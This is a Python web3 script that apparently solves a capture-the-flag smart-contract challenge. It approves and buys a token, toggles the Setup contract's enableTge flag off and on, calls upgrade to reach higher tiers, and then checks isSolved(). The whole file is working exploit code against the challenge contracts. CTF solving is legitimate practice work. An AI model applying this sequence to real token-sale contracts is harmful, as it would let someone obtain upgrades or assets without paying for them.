from web3 import Web3

RPC_URL = "http://challenges.1pc.tf:56492/<uuid>"
PRIVKEY = "<your-private-key>"
SETUP   = "<setup-contract-address>"

w3 = Web3(Web3.HTTPProvider(RPC_URL))
acct = w3.eth.account.from_key(PRIVKEY)

def send_tx(to, data):
    tx = {
        "from": acct.address,
        "to": Web3.to_checksum_address(to),
        "data": data,
        "gas": 500_000,
        "gasPrice": w3.eth.gas_price,
        "nonce": w3.eth.get_transaction_count(acct.address),
        "chainId": w3.eth.chain_id,
    }
    signed = acct.sign_transaction(tx)
    h = w3.eth.send_raw_transaction(signed.raw_transaction)
    r = w3.eth.wait_for_transaction_receipt(h)
    assert r.status == 1
    return r

def call(to, data):
    return w3.eth.call({"to": Web3.to_checksum_address(to), "data": data})

tge_addr   = "0x" + call(SETUP, w3.keccak(text="tge()")[:4]).hex()[-40:]
token_addr = "0x" + call(SETUP, w3.keccak(text="token()")[:4]).hex()[-40:]

approve_sel = w3.keccak(text="approve(address,uint256)")[:4]
buy_sel     = w3.keccak(text="buy()")[:4]
enable_sel  = w3.keccak(text="enableTge(bool)")[:4]
upgrade_sel = w3.keccak(text="upgrade(uint256)")[:4]
is_solved_sel = w3.keccak(text="isSolved()")[:4]

def encode_addr(addr): return bytes.fromhex(addr.replace("0x","").lower().zfill(64))
def encode_uint(v):    return v.to_bytes(32, "big")
send_tx(token_addr, approve_sel + encode_addr(tge_addr) + encode_uint(15))
send_tx(tge_addr, buy_sel)
send_tx(SETUP, enable_sel + encode_uint(0))
send_tx(SETUP, enable_sel + encode_uint(1))
send_tx(tge_addr, upgrade_sel + encode_uint(2))
send_tx(tge_addr, upgrade_sel + encode_uint(3))

print(f"isSolved() = {int.from_bytes(call(SETUP, is_solved_sel)[-32:], 'big') == 1}")

